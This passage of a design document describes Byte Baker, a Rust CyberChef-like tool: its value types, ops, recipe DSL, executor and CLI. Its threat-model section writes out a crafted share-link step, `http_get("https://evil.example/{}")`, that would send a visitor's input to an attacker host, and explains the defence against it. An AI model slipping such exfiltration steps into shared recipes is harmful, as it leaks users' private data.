# Byte Baker — Design

Byte Baker is a data-transformation workbench in the spirit of CyberChef, written
entirely in Rust. Users build a *recipe* (a pipeline of operations, with branching)
in a static web UI, then export it as a small script that runs over bulk data on
their own machine with the `bytebaker` CLI. The same engine runs in both places.

## Goals

- **One engine, two hosts.** Every operation is implemented once in Rust (`bb-core`)
  and compiled natively for the CLI and to wasm for the browser. A recipe gives the
  same result in both, except where the platform differs (e.g. CORS on HTTP in the
  browser).
- **Recipes are text.** A small, readable DSL is the main format. The UI generates
  it, the CLI runs it, and people can write it by hand. The UI can also parse a
  script back into the visual editor.
- **Typed values, not just bytes.** Operations pass a small set of concrete types
  (bytes, text, numbers, lists, maps, …) so things like DNS answers, HTTP responses
  and JSON can be handled as structured data.
- **Control flow.** Conditionals (`if`/`elif`/`else`), parallel forks, map over
  lists, filter, and try/catch, all available in both the UI and the DSL.
- **Static frontend.** Leptos in CSR mode, built with trunk to plain
  HTML/JS/wasm. No server; it can be hosted anywhere or opened locally.

## Non-goals (for the MVP)

- Matching CyberChef's full set of ~450 operations. The registry is built so
  operations are easy to add.
- A plugin ABI for loading operations at runtime.
- Streaming of very large single inputs. Values are fully in memory. Bulk work is
  handled by running over many inputs (files or lines).

## Workspace layout

```
byte-baker/
├── mise.toml            # toolchain (rust + wasm target, trunk) and tasks
├── Cargo.toml           # workspace
├── docs/DESIGN.md
├── examples/            # sample .bbk recipes
└── crates/
    ├── bb-core/         # byte-baker-core: Value, Op registry, ops, recipe AST, DSL, executor
    ├── bb-cli/          # byte-baker: `bytebaker` binary (also a library: embedded-recipe runner)
    ├── bb-macros/       # byte-baker-macros: main!/recipe!, recipes checked at compile time
    └── bb-web/          # Leptos CSR app (trunk), not published
```

The three published crates (package names above; library names stay `bb_core`,
`bb_cli`, `bb_macros`) are released together at one version and pin each
other with `=version`. A tag push runs `.github/workflows/release.yml`, which
publishes them in dependency order using crates.io Trusted Publishing, then
creates a GitHub release with binaries for Linux (static musl), macOS and
Windows (`binaries.yml`, which builds and attaches each target on its own
in `binary.yml`, so a missing macOS runner doesn't hold up the rest), and deploys GitHub Pages (`pages.yml`: the landing
page from `landing/` at `/`, the web UI at `/app/`, the book at `/book/`,
built by `mise run site`, which also writes `/sitemap.xml` from the pages
it finds; `SITE_URL` changes the address the site states, for forks and
mirrors). The landing page is hand-written HTML with real
text for search engines; its examples' "Open in the app" links are share
links built in the browser with `CompressionStream("deflate-raw")`. Its recipes and shell commands are highlighted with the book's
`highlight-bbk.js` on mdbook's highlight.js, which `mise run site` copies
next to the page (mdbook hashes its asset names). Pages deploys only from release tags (or by hand, defaulting to the
latest tag). That way the web UI never offers operations the crates.io `bytebaker`
lacks, and exported recipes always run. CI (`ci.yml`) only builds the site.
Actions are pinned to commit SHAs (Dependabot updates them), and release/Pages
jobs use no build caches. See
`docs/book/src/releasing.md`. `mise run tag vX.Y.Z` (`.mise/tasks/tag`) does
a release end to end: checks the branch and tree, bumps the version
everywhere, commits, runs lint/tests/a publish dry run, tags, and pushes after
confirmation. The workflow skips crates whose version is already on crates.io,
so re-runs and the hand-published first release work. Each published crate has its own README (the
`byte-baker-core` example is also a doctest) and excludes its `tests/`, which
read files from elsewhere in the repo. The minimum Rust version is 1.88 (`if
let` chains, and the floor several dependencies declare); a CI job builds the
published crates with exactly that toolchain.

Third-party licence notices: `mise run licenses` runs cargo-about over the
whole workspace for every release target plus wasm (`about.toml`,
`about.hbs`) and writes `crates/bb-web/licenses.html`. Trunk copies it into
the web build (linked from the app's header and the landing page's footer),
and `binaries.yml` puts it in every CLI archive as
`THIRD-PARTY-LICENSES.html`. `about.toml` lists the licences we accept, all
permissive; a dependency under any other licence fails the web build, and so
CI's site job, until someone decides and adds it. The page also carries the
notice for the landing page's highlight.js, written by hand in `about.hbs`.

`bb-core` has no platform-specific code except under `cfg(target_arch = "wasm32")`
in the network ops.

## Data model: `Value`

```rust
enum Value {
    Null,
    Bool(bool),
    Int(i64),
    Float(f64),
    Text(String),
    Bytes(Vec<u8>),
    List(Vec<Value>),
    Map(BTreeMap<String, Value>),
}
```

Each operation declares an input `Kind` (`Bytes`, `Text`, `Number`, `List`,
`Map`, `Any`). The executor converts values implicitly where the conversion is
safe and unambiguous:

| from \ to | Bytes            | Text                      | Number       |
|-----------|------------------|---------------------------|--------------|
| Text      | UTF-8 bytes      | —                         | parse        |
| Bytes     | —                | UTF-8 (error if invalid)  | via Text     |
| Int/Float | decimal string   | decimal string            | —            |
| Bool/Null | via Text         | `true`/`false`/`null`     | error        |
| List/Map  | JSON             | JSON                      | error        |

Converting `Bytes → Text` is strict, so a recipe never corrupts binary data by
accident. To get lossy behaviour, use `decode_text(lossy=true)` explicitly.

**Truthiness**, used by conditions: `Null`, `false`, `0`, `0.0`, empty
text/bytes/list/map are false. Everything else is true.

**Rendering** (`Value::render_record`, shared by the CLI and the UI's "text"
view): `Bytes` are written raw and `Text` as-is. A `List` is written **one item
per line** (or per NUL with `-0`), so `regex_extract` behaves like `grep -o`.
Everything else is compact JSON. `--json` (CLI) and the "json" view (UI) force
JSON instead.

## Operations

```rust
struct OpDef {
    name: &'static str,          // "from_base64": snake_case, used in the DSL
    category: Category,          // Encoding, Text, Hashing, Crypto, Bitwise, Compression, Data, List, Math, Logic, State, Network, System
    description: &'static str,
    args: &'static [ArgSpec],    // name, kind, default, choices, help
    input: Kind,
    output: Kind,
    run: Runner,
}

enum Runner {
    Sync(fn(Value, &Args) -> Result<Value>),   // Args also carries the record's variable Env
    Async(fn(Value, Args, Ctx) -> LocalBoxFuture<'static, Result<Value>>),
}
```

- Ops are registered in a static `Registry` (a `BTreeMap` keyed by name). The UI
  palette and `bytebaker ops` are both generated from this metadata, so docs and UI never
  drift.
- **Embedding.** Programs that use `bb-core` as a library add their own ops with
  `register(&'static [OpDef])`. It swaps in a new global registry, so parsing,
  printing, plans and palettes need nothing else; a name that is taken, a
  keyword or not a plain word is refused. The `net` and `exec` cargo features
  (on by default) hold the ops that reach outside the process. Without them
  there is no reqwest or tokio in the build, and recipes that use those ops
  don't parse.
- `Args` holds named `Value`s, already checked and filled with defaults before the
  op runs. Ops read them with typed helpers (`args.str("delimiter")`).
- Async exists for network ops. Futures are `!Send` (`LocalBoxFuture`) because
  browser futures are `!Send`. For recipes with async ops, the CLI runs a
  single-threaded tokio runtime and gets concurrency from `buffered(jobs)`
  across records, which keeps output in order and fits network-bound bulk work.
- **Multi-core.** Sync recipes (the common, CPU-bound case) run on `-t N`
  worker threads, one per CPU by default. `Plan`, `Ctx` and `Env` hold `Rc`s,
  so nothing is shared between threads: each worker compiles its own plan from
  the `Recipe`. A reader thread cuts the input into numbered batches (up to
  1024 records or 64 KB, and early whenever its buffer drains, so a slow
  stream isn't held back). Workers run and render whole batches, joining
  plain outputs into one buffer, and the main thread writes batches back in
  order. A bounded permit channel caps the batches in flight, so memory stays
  flat. The `bytebaker` binary uses mimalloc (a default feature of `bb-cli`): with
  glibc malloc, freeing on one thread what another allocated made 12 threads
  *slower* than one.

### MVP operation set

| Category    | Ops |
|-------------|-----|
| Encoding    | `detect_encoding` (see below), `to_hex`, `from_hex`, `to_base64`, `from_base64` (standard/url, padding), `to_base32`, `from_base32`, `url_encode`, `url_decode`, `to_binary`, `from_binary`, `html_escape`, `html_unescape`, `decode_text`, `encode_text`; and in `ops/codecs.rs`: Base58 (bitcoin/ripple/flickr), Base62, Base85 (Ascii85/Z85/RFC 1924), Base45, octal, decimal, char codes (any base), hexdump (`hexdump -C` out; `hexdump -C`/`xxd` in), quoted-printable, string and Unicode escapes, Punycode (and IDN), Morse, `swap_endianness`; in `ops/numeric.rs`: `to_radix`/`from_radix` (integers in base 2–36, any length), `varint_encode`/`varint_decode` (LEB128, zigzag, signed LEB128); `mime_decode`/`mime_encode` (RFC 2047 encoded words, `ops/mime.rs`) |
| Text        | `upper`, `lower`, `reverse`, `trim`, `remove_whitespace` (spaces, tabs, newlines, other), `replace` (regex), `regex_extract`, `split`, `fields` (awk-style), `substring` (cut -c), `join`, `lines`, `length`, `rot13`, `rot47`, `prepend`, `append`, `format` (template: `{}`, `{0}`, `{key}`, `{$var}`); in `ops/extract.rs`: `extract` (IPs, emails, URLs, domains, MACs, hashes, paths, dates), `extract_all` (a map of all of them), `strings`; in `ops/textfmt.rs`: `change_case` (title, snake, camel…), `wrap`, `pad`, `number_lines`, `strip` (ANSI codes, HTML, NULs, control characters), `normalise_unicode`, `remove_diacritics`, `distance` (Levenshtein, Hamming); `diff` (`ops/diff.rs`; unified, inline or a list) |
| Hashing     | `md5`, `sha1`, `sha256`, `sha512`, `crc32`; `hash(algorithm)` (MD4/5, SHA-1, SHA-2, SHA-3, Keccak, BLAKE2b/s, BLAKE3, RIPEMD-160, Whirlpool, SM3), `all_hashes`, `shake`, `hmac`, `checksum` (Adler-32, Fletcher, CRC-8/16/32/64 variants), `ntlm` |
| Crypto      | `aes_encrypt`/`aes_decrypt` (AES-128/192/256; CBC, ECB, CTR, CFB, OFB, GCM with the tag appended), `chacha20_poly1305_encrypt`/`_decrypt` (and XChaCha20 with a 24-byte nonce), `des_encrypt`/`des_decrypt` (DES and 3DES; CBC, ECB), `jwt_decode`, `jwt_sign` (HS256/384/512), `jwt_verify` (HS*, RS*, PS*, ES256/384; key as PEM, DER, certificate, JWK or JWKS picked by `kid`), `x509_parse` (PEM, bundle, base64 or DER → subject, issuer, validity, key with SPKI SHA-256, SANs, usages, fingerprints), `csr_parse` (PKCS#10), `key_parse` (SPKI, PKCS#8, PKCS#1, SEC1; describes the key, never prints it). Keys, IVs and secrets as text, hex or base64. Added after the MVP (`ops/pubkey.rs`, `ops/pgp.rs`): `rsa_encrypt`/`rsa_decrypt` (OAEP or PKCS#1 v1.5), `rsa_sign`/`rsa_verify` (PKCS#1 v1.5 or PSS), `ecdsa_sign`/`ecdsa_verify` (P-256/P-384, RFC 6979, DER or raw), `pgp_armour`/`pgp_dearmour`, `to_pem`/`from_pem` (any label; one block or all); key derivation (`ops/kdf.rs`): `pbkdf2`, `hkdf` (any HMAC hash), `scrypt`, `evp_bytes_to_key` (`openssl enc`'s old KDF); password hashing (`ops/password.rs`): `password_hash` (Argon2id/i/d, bcrypt, scrypt, PBKDF2, SHA-crypt, MD5-crypt, apr1), `password_verify` (constant-time; also Django and Werkzeug strings), `password_hash_parse`; more ciphers: `blowfish_encrypt`/`_decrypt` and `sm4_encrypt`/`_decrypt` (CBC, ECB, CTR, CFB, OFB, like AES), `rc4` (with `drop`), `salsa20` (Salsa20 and XSalsa20, 20/12/8 rounds), `aes_key_wrap`/`aes_key_unwrap` (RFC 3394 and 5649), `fernet_encrypt`/`fernet_decrypt` (`ops/ciphers.rs`); keys (`ops/keytools.rs`): `key_generate` (RSA 2048–4096, P-256, P-384; PEM or JWK), `public_key` (from a private key, certificate, CSR or JWK), `to_jwk`/`from_jwk`, `jwk_thumbprint` (RFC 7638), `ecdsa_signature_convert` (DER, raw, {r, s}); `ssh_key_parse` (OpenSSH public keys, authorized_keys, known_hosts, certificates, RFC 4716, private key headers; `ops/ssh.rs`), `crl_parse` (X.509 CRLs) |
| Bitwise     | `xor`, `bitwise` (and/or/xor/add/sub with a repeating key), `invert_bits`, `bit_shift`, `rotate_bits` (per byte or carried through), `xor_brute_force` (1–2 byte keys, crib, English scoring) |
| Compression | `gzip`, `gunzip`, `zlib_deflate`, `zlib_inflate`, `raw_deflate`, `raw_inflate`, `bzip2`/`bunzip2`, `xz`/`unxz`, `lzma`/`unlzma` (.lzma "alone"), `lz4`/`unlz4` (frames); `unzip`/`zip` and `untar`/`tar` (`ops/archive.rs`: lists of `{name, type, data, size, modified, mode, link}` entries) |
| Data        | `json_parse`, `json_stringify`, `jq` (jq-style filter), `csv_parse`/`csv_format` (RFC 4180), `yaml_parse`/`yaml_format` (YAML 1.2 core schema; `ops/yaml.rs`), `protobuf_decode` (schemaless), `protobuf_encode`, `asn1_parse` (DER tree, like `openssl asn1parse`), `oid_encode`/`oid_decode` (dotted or named OID ⇄ DER bytes), `cbor_decode`/`cbor_encode`, `msgpack_decode`/`msgpack_encode` (`ops/binfmt.rs`), `mime_parse` (email and MIME messages → headers, parts, decoded bodies and file names), `bson_decode`/`bson_encode` (`ops/bson.rs`; MongoDB Extended JSON wrappers for ObjectId, dates, Decimal128…), `pack`/`unpack` (Python `struct` formats: integers, half/single/double floats, byte strings), `get` (path such as `a.b.0`), `keys`, `values`, `to_text`, `to_bytes`, `to_number`, `const`, `entropy`, `save` / `load` (variables) |
| List        | `first`, `last`, `nth`, `slice`, `count`, `unique`, `sort` (numeric, by key), `flatten`, `frequencies` (uniq -c), `group_by`, `union`, `intersection`, `difference`, `symmetric_difference` (on a list of lists, e.g. from `fork`) |
| Math        | `math` (+ - * / % pow min max), `round`, `sum`, `min`, `max`, `mean`, `median`, `stddev`, `variance`, `luhn` |
| Time        | `date_parse` (text or number → map: ISO 8601, RFC 2822, logs, Unix s/ms/µs/ns, FILETIME, WebKit, Cocoa, strftime), `date_format` (same formats out, converting zones), `date_add` (calendar-aware durations), `date_diff` (of a list of two dates) |
| Logic       | `contains`, `matches` (regex), `starts_with`, `ends_with`, `equals`, `is_hex`, `is_base64`, `is_utf8`, `not` |
| Network     | `dns_lookup` (A/AAAA/MX/TXT/NS/CNAME/…, resolver `doh` or `system`), `http_request` (method, url, headers, body → Map), `http_get` (→ body bytes). On addresses, without using the network (`ops/netaddr.rs`): `url_parse`, `defang`/`refang`, `ip_parse` (any notation → type, integer, expanded, PTR name…), `cidr_parse`, `cidr_expand`, `in_cidr`, `mac_format` |
| System      | `exec` (run a program per record; CLI only, needs `--allow-exec`) |

**`exec` safety.** Without `shell=true`, the command is split into words and
`{}`/`{$var}` are filled in *per word*. No shell is involved, so data can't
inject commands. With `shell=true` it runs `sh -c <command>`, and the value is
passed as `$1`, never spliced into the script. `exec` fails unless the CLI was
started with `--allow-exec`, so a recipe someone sends you can't run programs
unless you opt in.

**Network notes**

- `dns_lookup` uses DNS-over-HTTPS (JSON API, Cloudflare by default; the
  endpoint can be changed), so it works the same in the browser and the CLI. On
  native builds, `resolver="system"` uses the OS resolver for A/AAAA.
- HTTP uses `reqwest`: rustls on native, `fetch` on wasm. In the browser,
  requests are subject to CORS. The UI shows a hint when a request fails that
  way. `url` arguments support `{}` templating with the current value, e.g.
  `http_get(url="https://api.example/{}")`.
- The CLI has a `--no-net` flag that makes network ops fail, for running
  untrusted recipes safely.

## Recipe AST

```rust
struct Recipe { steps: Vec<Node> }

enum Node {
    Op    { op: String, args: BTreeMap<String, Value>, disabled: bool },
    If    { branches: Vec<(Cond, Vec<Node>)>, otherwise: Vec<Node> },  // if / elif / else
    Fork  { branches: Vec<Vec<Node>> },        // each branch gets a copy of the input → List
    Map   { body: Vec<Node> },                 // run body on each element of a List → List
    Filter{ cond: Cond },                      // keep List elements where cond is truthy
    Try   { body: Vec<Node>, catch: Vec<Node> },// on error, run catch on the *original* input ($error set)
    Where { cond: Cond },                      // drop the record unless cond holds (grep)
    Skip,                                      // drop the record
    Comment { text: String, trailing: bool },  // `# text`; passes the value through
}

struct Cond { negate: bool, steps: Vec<Node> }
```

**Comments are steps.** A `# comment` line in a list of steps (the recipe,
a block, a `( ... )` condition) parses to `Node::Comment`; one at the end
of a step's line is `trailing` and prints there again. So `check --write`,
the web UI (a one-line "#" card) and share links keep them. The executor
leaves them out when compiling, so they don't get in the way of the
peephole optimisations or `Plan::prefilter`, and `run_traced` still
reports each step by its index in the recipe. Comments where no step can
go (inside an argument list, between `fork` branches, before `elif`/`else`/
`catch`) are dropped. The **header**, the leading `#` lines (`dsl::header`:
shebang, description, `# expect:`, `# var`, `# input:`), describes the file
and isn't part of the recipe. So a recipe that starts with a comment is
printed with a blank first line, or it would read back as the header. The
edit helpers (`insert`, `remove`, `move_node`) give a trailing comment its
own line when its step moves away, and a moved comment always gets its own.

A **condition is itself a pipeline**. It runs on a copy of the current value,
and its result's truthiness decides the branch. The current value is never
changed by a condition. So `if contains("PK")`, `if is_base64` and
`if (from_base64 | length | ...)` all work the same way.

The AST is `serde`-serializable. The UI keeps it as its state and persists it
(as DSL text) in the URL fragment and in localStorage. The input (up to 1 MB;
files as one char per byte) is never in the address bar's URL.

**Input belongs to the tab.** Each tab keeps its own recipe, input and
network setting in sessionStorage (`byte-baker.tab.*`), so a reload brings
them back and two tabs can work on different inputs. A page load counts as
"this tab's own" only when sessionStorage has a recipe and the address bar's
recipe (if any) prints the same; a share link (`#z=`) never does. Anything
else — a link, a new tab, the same tab navigated to a different recipe —
might carry someone else's recipe, so:

- it gets the link's input or the sample, never a saved one. The last input
  used anywhere (`byte-baker.input` in localStorage, written only when the
  input changes) is offered by a "Restore last input" button, and only a
  click brings it back;
- network steps are off when the recipe has any (the "network" checkbox
  starts unticked) and the Output pane says so, with an "Allow network"
  button. The choice is kept for the tab.

Otherwise a crafted link with `http_get("https://evil.example/{}")` and
auto-run (on by default) would send off whatever the visitor last pasted:
CORS stops a page reading the response, not the request going out.

A `hashchange` event (a link pasted into the address bar of an open app,
or followed from within it) reloads the page, so it goes through the same
check; the app's own address-bar updates use `history.replaceState`, which
fires none.

**Share links.** The Share button builds `#z=<data>`: JSON with the recipe,
per-line flag, variables and (if "include input" is ticked, up to 1 MiB) the
input, raw-deflated and base64url-encoded (`bb_core::share`, also used by `bytebaker share`). The
fragment never reaches the server, so sharing uploads nothing. Opening a `z=`
link restores all of it, including the input; inflating is capped at 64 MiB.
After that the address bar goes back to the readable `#recipe=` form, which
links still accept.

## The DSL (`.bbk` files)

### Example

```bbk
#!/usr/bin/env -S bytebaker run
# Decode base64 blobs; pretty-print JSON, hexdump anything else.
trim
from_base64
if is_utf8 {
  if matches("^\\s*[\\[{]") {
    json_parse | json_stringify(pretty=true)
  }
} else {
  to_hex(delimiter=" ")
}
```

```bbk
# For each domain (one per line, using --lines), fetch MX and A records in parallel.
fork {
  branch { dns_lookup(type="MX") }
  branch { dns_lookup(type="A") }
}
json_stringify
```

### Grammar

<!-- ANCHOR: grammar -->
```
recipe   := sep* (stmt (sep+ stmt)*)? sep*
sep      := NEWLINE | '|' | ';'
stmt     := call | if | fork | map | replace | filter | try | where | 'skip' | VAR | '-' call   # '-' = disabled step
VAR      := '$' IDENT                                            # shorthand for load("IDENT")
where    := 'where' cond
call     := IDENT ( '(' (arg (',' arg)*)? ','? ')' )?
arg      := IDENT '=' literal | literal                         # positional fills args in declared order
literal  := STRING | NUMBER | 'true' | 'false' | 'null'
if       := 'if' cond block ('elif' cond block)* ('else' block)?
cond     := ('not' | '!')? (call | VAR | '(' recipe ')')
block    := '{' recipe '}'
fork     := 'fork' '{' sep* ('branch' block sep*)* '}'
map      := 'map' block
replace  := call block                                          # call is `replace`, without `with`
filter   := 'filter' cond
try      := 'try' block ('catch' block)?
comment  := '#' … end of line
STRING   := '"' with escapes \n \t \r \\ \" \0 \xNN \u{…} '"'  |  'r"…"' / 'r#"…"#' (raw; any number of #)
```
<!-- ANCHOR_END: grammar -->

- Parsing needs the `Registry`. Positional arguments are resolved to names,
  unknown ops and arguments are reported with line and column, and argument
  types are checked. Errors use a single `Diagnostic { span, message }` type,
  shown both in the UI editor and in the CLI.
- The **printer** writes canonical form: one step per line, two-space indent,
  named arguments, defaults left out. `parse(print(ast)) == ast` is a tested
  invariant. It is how the UI does both "export script" and "import script".

## Executor

```rust
type Outcome = Result<Option<Value>, ExecError>;   // None = record dropped
async fn run_with(recipe: &Recipe, input: Value, ctx: &Ctx, env: &Env) -> Outcome
```

- Walks the AST recursively (boxed async recursion).
- **Dropping records.** `skip` and a failed `where` end the current record with
  `None`, and the CLI prints nothing for it (grep semantics). Inside `map`, a
  dropped item is removed from the result, so `map` doubles as filter-map.
- **`map` scheduling.** A `map` whose body is all synchronous runs its items
  one after another, so only one item's intermediate values are alive at a
  time. A body with network or `exec` steps runs up to `Options::map_jobs`
  items at once (the CLI's `-j`), keeping their order.
- **`replace` with a block** runs its steps on each match, scheduled like
  `map`, then rebuilds the text. A dropped match stays as it was (rather than
  vanishing), so a `where` inside picks which matches to change.
- **`collect`.** In the CLI, a top-level `collect` step splits the recipe
  (`Recipe::split_collect`): records run the steps before it, on every core
  when they're sync, and the steps after it run once on the list of their
  results, with `$files` set (awk's `END`). Unlike `--slurp`, the raw input
  and each record's intermediate values are never held all at once. Run on a
  single value, as an ordinary op, it makes a one-item list, so a recipe
  means the same with one input as with many.
  Inside `fork`, a dropped branch gives `null`, so positions stay stable. Inside
  a condition, dropping counts as false.
- **Variables (`Env`).** These are per record. The CLI sets `$file`, `$name`
  (basename), `$line` and `$index`, plus `$files` with `--slurp` and after
  `collect`. `catch` sets
  `$error`. `save("x")` stores a value and `$x` / `{$x.path}` read it. `map`
  items and `fork` branches get a copy of the variables, so their writes don't
  leak out and concurrent items can't race.
- `ExecError` carries the path to the failing node (e.g. `steps[2].then[0]`), so
  the UI can highlight the failing step.
- `Ctx` holds platform `Options` (`allow_net`, `allow_exec`, DoH endpoint) and
  an HTTP client.
- `run_traced` calls back with the value after each top-level step (or `None`
  where the record was dropped). The UI uses it for per-step previews.

## CLI (`bytebaker`)

The command was called `bb` until 0.2. It was renamed because Babashka (a
Clojure scripting tool) installs a `bb` too, and `.bb` is already used by
Babashka scripts and by BitBake (Yocto) recipes. The crate and project keep
the name Byte Baker; scripts use `.bbk`. Shebang lines naming `bb` still
work in `bytebaker build`, and the web UI's library still imports `.bb` files.

```
bytebaker run <RECIPE> [INPUT...]       # RECIPE: path to .bbk file, or @name for a saved recipe
bytebaker run -e '<dsl>' [INPUT...]     # inline recipe
bytebaker check <RECIPE>...             # parse + validate, print canonical form with --fmt, run tests with --test
bytebaker ops [--json] [NAME]           # list / describe operations
bytebaker build <RECIPE>                # compile into a standalone program
bytebaker recipes [NAME] [--import F]   # list, print or import saved recipes (--names: names only)
bytebaker share <RECIPE>                # print a web app link (--input, -v, --url)
bytebaker completions <SHELL>           # print shell completions (clap_complete; @saved names in bash/zsh/fish)
```

`run` options:

<!-- ANCHOR: cli_flags -->
| flag | meaning |
|------|---------|
| (no inputs) | read stdin |
| (default) | each input file is one record (bytes) |
| `-l, --lines` | each line is a record, **streamed** (works with `tail -f`), one output line each |
| `-0, --null` | NUL-separated records in and out (`find -print0`, `xargs -0`) |
| `-s, --slurp` | gather every record into one list and run once. Usually a top-level `collect` step is better: it runs the steps before it per record, in parallel |
| `-f, --files-from FILE` | read input paths from FILE or `-` (newline- or NUL-separated) |
| `-i, --in-place` | rewrite each input file (atomically; `--backup SUFFIX`). Files with a failing record are left unchanged |
| `-o, --out-dir DIR` | write each file's result to `DIR/<name><--ext>` |
| `--json` | print outputs as compact JSON |
| `--jsonl` | emit `{source, line, input, output\|error}` records |
| `-t, --threads N` | worker threads for sync recipes (default: one per CPU; `-t 1` for none); output order is kept |
| `-j, --jobs N` | records (and `map` items) in flight at once for recipes with network or `exec` steps (default 8); output order is kept |
| `-k, --keep-going` | report per-record errors and continue (exit code 2 if any failed) |
| `-m, --max-count N` | stop after N records have produced output, without reading the rest (`grep -m`, `head -n`) |
| `--line-buffered` | flush after every record (automatic on a terminal) |
| `--no-net` / `--allow-exec` | disable network ops / enable `exec` |
<!-- ANCHOR_END: cli_flags -->

Records are read lazily, and at most `jobs` are in flight at once, so memory is
bounded for large inputs (except `--slurp`, `--in-place`, `--out-dir` and the
results gathered by `collect`, which are held until the end). If stdout is closed (`| head`), `bytebaker` exits quietly.

### Shell idioms

<!-- ANCHOR: shell_idioms -->
| shell | bytebaker |
|-------|----|
| `grep -Hn ERROR *.log` | `bytebaker run -le 'where contains("ERROR") \| format("{$file}:{$line}:{}")' *.log` |
| `grep -v '^#'` | `bytebaker run -le 'where not starts_with("#")'` |
| `grep -oE '[0-9]+'` | `bytebaker run -le 'regex_extract(r"\d+")'` |
| `grep -oE '<IP regex>' \| sort -u` | `bytebaker run -e 'extract("ip", unique=true)'` |
| `grepcidr 10.0.0.0/8` (address first on the line) | `bytebaker run -le 'where (fields \| get("0") \| in_cidr("10.0.0.0/8"))'` |
| `diff -u old new` | `bytebaker run -s -e diff old new` |
| `fold -s -w 72` | `bytebaker run -e 'wrap(width=72)'` |
| `strings -n 6 prog` | `bytebaker run -e 'strings(min=6)' prog` |
| `sed -i 's/a/b/g' *.txt` | `bytebaker run -i -le 'replace("a", with="b")' *.txt` |
| `head -n 3` | `bytebaker run -m 3 -le ''` |
| `grep -m 5 ERROR` | `bytebaker run -m 5 -le 'where contains("ERROR")'` |
| `sed '/^END$/q'` / `sed '/^END$/Q'` | `bytebaker run -le 'if equals("END") { stop }'` / `{ stop \| skip }` |
| `awk '{print $2, $1}'` | `bytebaker run -le 'fields \| format("{1} {0}")'` |
| `awk '$2 > 28 {print $1}'` | `bytebaker run -le 'fields \| where (get("1") \| compare(">", 28)) \| get("0")'` |
| `awk '{s+=$3} END {print s}'` | `bytebaker run -le 'fields \| get("2") \| collect \| sum'` |
| `awk '{s[$1]+=$3} END {for (k in s) print k, s[k]}'` | `bytebaker run -le 'fields \| collect \| aggregate(by="0", value="2") \| map { format("{key} {value}") }'` |
| `sort \| uniq -c \| sort -rn` | `bytebaker run -le 'collect \| frequencies \| map { format("{count} {value}") }'` |
| `sort -s -k2n` | `bytebaker run -le 'fork { branch {} branch { fields \| get("1") } } \| collect \| sort(numeric=true, by="1") \| map { get("0") }'` |
| `tr ' ' '\n' \| sort \| uniq -c \| sort -rn` | `bytebaker run -e 'fields \| frequencies \| map { format("{count} {value}") }'` |
| `find . -print0 \| xargs -0 sha256sum` | `find . -type f -print0 \| bytebaker run -0 -f - -e 'sha256 \| format("{} {$file}")'` |
| `xxd file` / `xxd -r` | `bytebaker run -e to_hexdump file` / `bytebaker run -e from_hexdump` |
| `cut -d, -f2 data.csv` (but quote-aware) | `bytebaker run -e 'csv_parse \| map { get("email") }' data.csv` |
| `awk -F, '$3 > 30' data.csv` | `bytebaker run -e 'csv_parse \| filter (get("age") \| compare(">", 30)) \| csv_format' data.csv` |
| `awk '{s+=$2; print s}'` (running total) | `bytebaker run -le 'fields \| get("1", default=0) \| acc_add("s")'` |
| `sed -n '/^BEGIN/,/^END/p'` | `bytebaker run -le 'where between("^BEGIN", "^END")'` |
| `uniq` | `bytebaker run -le 'where changed'` |
| `awk '!seen[$1]++'` | `bytebaker run -le 'where (fields \| first_time(by="0"))'` |
| `awk 'BEGIN {print "n"} {print}'` | `bytebaker run -le 'if once { prepend("n\n") }'` |
| `unzip -Z1 a.zip` / `tar -tzf a.tgz` | `bytebaker run -e 'unzip \| map { get("name") }' a.zip` / `bytebaker run -e 'gunzip \| untar \| map { get("name") }' a.tgz` |
| `munpack -t msg.eml` (list attachments) | `bytebaker run examples/eml-attachments.bbk msg.eml` |
| `bzcat a.bz2` / `xzcat a.xz` / `lz4cat a.lz4` | `bytebaker run -e bunzip2 a.bz2` / `bytebaker run -e unxz a.xz` / `bytebaker run -e unlz4 a.lz4` |
| `tar -tJf a.tar.xz` | `bytebaker run -e 'unxz \| untar \| map { get("name") }' a.tar.xz` |
| `unzip -p a.zip conf.xml` | `bytebaker run -e 'unzip \| filter (get("name") \| equals("conf.xml")) \| first \| get("data")' a.zip` |
| `comm -12 <(sort a) <(sort b)` | `bytebaker run -s -e 'map { lines } \| intersection' a b` |
| `date -u -d @1718798400 +%F` | `echo 1718798400 \| bytebaker run -le 'date_format("%F")'` |
| `TZ=Asia/Tokyo date -d "$t"` | `bytebaker run -le 'date_format(tz="Asia/Tokyo")'` |
| `yq -o json . a.yaml` / `yq -P . a.json` | `bytebaker run -e 'yaml_parse \| json_stringify(pretty=true)' a.yaml` / `bytebaker run -e 'json_parse \| yaml_format' a.json` |
| `jq -r 'select(.ok) \| .name'` | `bytebaker run -le 'where jq(".ok") \| jq(".name")'` |
| `xargs -P8 -n1 dig +short` | `bytebaker run -j8 --allow-exec -le 'exec("dig +short {}")'` |
<!-- ANCHOR_END: shell_idioms -->

**State across records.** The State ops keep values for the whole run in a
`State` (a shared map) that every record's `Env` points to, and that
`map`/`fork` copies and the `collect` tail share. `acc_add`/`acc_get`/`acc_set`
use names the recipe chooses; `between`, `changed`, `first_time` and `once`
keep their own state, keyed by their location, which the plan passes as a
hidden `@id` argument (so two `between`s don't mix). A plan that contains any
of them (outside disabled steps) is *stateful*: the CLI then skips its
worker threads and runs with `-j 1`, so records are seen one at a time, in
input order; the web UI runs lines in order anyway. awk's `BEGIN` is covered
without a block of its own: `-v` sets variables, totals start at 0, and
`if once { prepend("header\n") }` writes a header before the first output.

**Early exit.** The `stop` op sets a flag in the record's `Env` (shared with
its `map`/`fork` copies, and it makes the plan use per-record environments).
The CLI reads it after the record and passes it on with the result; the
writer, which handles results in input order, finishes the run after that
record: later records already run by other threads are discarded, and no
more input is read. `-m N` stops the same way once N records have produced
output (workers then don't merge records' outputs, so each can be counted).
After a stop, a `collect` tail still runs on what was gathered, and
`--in-place` rewrites only the files that were reached (the last one up to
the stop, like `sed -i q`). The web UI's per-line mode stops the same way.

Because `#` starts a comment, a recipe with `#!/usr/bin/env -S bytebaker run` as its
first line can be made executable and run directly: `./decode.bbk *.txt`.

### Example inputs

`# input: TEXT` in the header (`dsl::header_input`) is an input to show the
recipe with. `bytebaker share` puts it in the link; `run` ignores it. The web
library keeps one per recipe, only when the user ticks a box: inputs may be
private, and downloads and exports carry it. Loading a recipe never replaces
an input the user typed. Test inputs are shared only with `--example`, for
the same reason. An unreadable `# input:` is an error in `share` but ignored
on import, where it may be an ordinary comment.

### Recipe tests (`bytebaker check --test`)

`dsl::expectations` reads the `# expect: INPUT => OUTPUT` lines. An unquoted
side is literal text, so simple tests need no escaping; a side that starts
like a string literal must be one. One after the header is an error rather
